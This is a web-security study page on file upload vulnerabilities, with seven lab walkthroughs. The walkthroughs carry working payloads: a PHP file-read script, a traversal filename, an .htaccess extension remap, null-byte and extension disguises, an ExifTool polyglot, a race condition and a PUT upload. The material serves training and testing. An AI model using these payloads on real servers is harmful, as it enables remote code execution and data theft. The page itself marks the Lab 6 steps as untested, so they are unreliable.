[Home](../README.md) / [Web security](README.md) / Files and server

# File upload vulnerabilities

| Reference | Details |
|---|---|
| **Summary** | Insufficient validation allows dangerous files to be uploaded. |
| **Impact** | Remote code execution and full server compromise. |
| **Typical severity** | High to Critical |
| **CWE** | [CWE-434](https://cwe.mitre.org/data/definitions/434.html) |
| **OWASP Top 10 (2025)** | A06 Insecure Design |
| **Where to test** | Avatars, documents, import functions, file name, type and content checks |
| **Tools** | Burp Suite, ExifTool |
| **Remediation** | Allow only required file types, rename files and store them outside the web root. |
| **Practice** | 7 step-by-step labs |

**On this page:** [Description](#description) · [Impact](#impact) · [How uploads are sent](#how-uploads-are-sent) · [Labs](#labs) · [Other risks](#other-risks) · [Mitigation](#mitigation)

## Description

A site lets users upload files without checking them properly.

## Impact

It depends on what the site fails to check (size, type, name or content) and what it does with the file afterwards.

- **Web shell:** a server-side script gives the attacker control of the server.
- **Overwritten files:** a file with the same name replaces an important one.
- **Wrong location:** with directory traversal, the file lands in another folder.
- **Denial of service:** very large files fill the disk.

## How uploads are sent

| Content type | Used for |
|---|---|
| `application/x-www-form-urlencoded` | Short text, such as a name or address |
| `multipart/form-data` | Files, such as images and PDFs |

## Labs

Select a lab to open its steps.

The goal in every lab is to read `/home/carlos/secret`. Save this as `exploit.php`:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

<details>
<summary><b>Lab 1: No restrictions</b></summary>

**Goal:** Read the secret that belongs to `carlos`.

**Method:** The file type is not validated, so a server-side script can be uploaded and executed.

**Steps**

1. Log in and upload `exploit.php` as your avatar.
2. Open `/files/avatars/exploit.php`.
3. Copy the secret and submit it.

</details>

<details>
<summary><b>Lab 2: Content-Type check</b></summary>

**Goal:** Read the secret that belongs to `carlos`.

**Method:** The application relies on the `Content-Type` header, which the client controls.

**Steps**

1. Upload `exploit.php`. Only images are allowed.
2. Send the upload request to Repeater and change the file's type to `Content-Type: image/jpeg`.
3. Open the file and submit the secret.

</details>

<details>
<summary><b>Lab 3: Upload with path traversal</b></summary>

**Goal:** Read the secret that belongs to `carlos`.

**Method:** Scripts do not run in the upload folder. Path traversal in the file name places the file in a folder where they do.

**Steps**

1. Upload `exploit.php` and open it. You see the code, not the result.
2. In Repeater, change the name. The slash is encoded so that it isn't removed:

```http
Content-Disposition: form-data; name="avatar"; filename="..%2fexploit.php"
```

3. Open `/files/avatars/..%2fexploit.php`, which is the same as `/files/exploit.php`.
4. Submit the secret.

</details>

<details>
<summary><b>Lab 4: Blocked extensions</b></summary>

**Goal:** Read the secret that belongs to `carlos`.

**Method:** `.php` is blocked, but an uploaded Apache configuration file maps a new extension to PHP.

**Steps**

1. Upload a file named `.htaccess` with content type `text/plain` and this content:

```apache
AddType application/x-httpd-php .l33t
```

2. Upload the PHP file again as `exploit.l33t`.
3. Open `/files/avatars/exploit.l33t` and submit the secret.

</details>

<details>
<summary><b>Lab 5: Disguised extension</b></summary>

**Goal:** Read the secret that belongs to `carlos`.

**Method:** The check accepts the final `.jpg` extension, but a null byte truncates the name when the file is saved.

**Steps**

1. In Repeater, change the file name to `exploit.php%00.jpg`.
2. The reply says that `exploit.php` was uploaded.
3. Open it and submit the secret.

**Other disguises to try:**

```text
exploit.php.jpg
exploit.php.
exploit%2Ephp
exploit.asp;.jpg
exploit.asp%00.jpg
exploit.p.phphp
```

</details>

<details>
<summary><b>Lab 6: Polyglot file</b></summary>

**Goal:** Read the secret that belongs to `carlos`.

**Method:** The application validates the image content. A polyglot file is a valid image that contains PHP code in its metadata.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Take any JPG and add the code to its metadata with ExifTool:

```bash
exiftool -Comment="<?php echo 'START ' . file_get_contents('/home/carlos/secret') . ' END'; ?>" image.jpg -o polyglot.php
```

2. Upload `polyglot.php`.
3. Open it. Among the image data, find the text between `START` and `END`.
4. Submit the secret.

</details>

<details>
<summary><b>Lab 7: Race condition</b></summary>

**Goal:** Read the secret that belongs to `carlos`.

**Method:** The file is saved before it is validated, so it can be requested during that interval.

**Steps**

1. Prepare two requests in Repeater: the upload of `exploit.php` and `GET /files/avatars/exploit.php`.
2. Copy the `GET` request several times and put all tabs in one group.
3. Choose **Send group in parallel**. Turbo Intruder also works.
4. One reply contains the secret. If not, try again.

**Uploads from a URL:** the file may go to a randomly named folder. If the name comes from a weak function, such as PHP's `uniqid()`, it may be guessed. A larger file, with the code first and padding after it, gives you more time.

</details>

## Other risks

- **Stored XSS:** HTML and SVG files can contain scripts.
- **XXE:** Office and other XML-based files may be parsed on the server.
- **PUT requests:** some servers accept files this way even without an upload page:

```http
PUT /images/exploit.php HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-httpd-php
Content-Length: 49

<?php echo file_get_contents('/path/to/file'); ?>
```

## Mitigation

- Allow only a fixed list of file extensions.
- Reject names that contain folder parts such as `../`.
- Rename uploaded files.
- Move files to permanent storage only after all checks pass.
- Use a proven framework for uploads.

---

Previous: [File inclusion (LFI and RFI)](29-file-inclusion.md) | Next: [Directory listing](31-directory-listing.md)
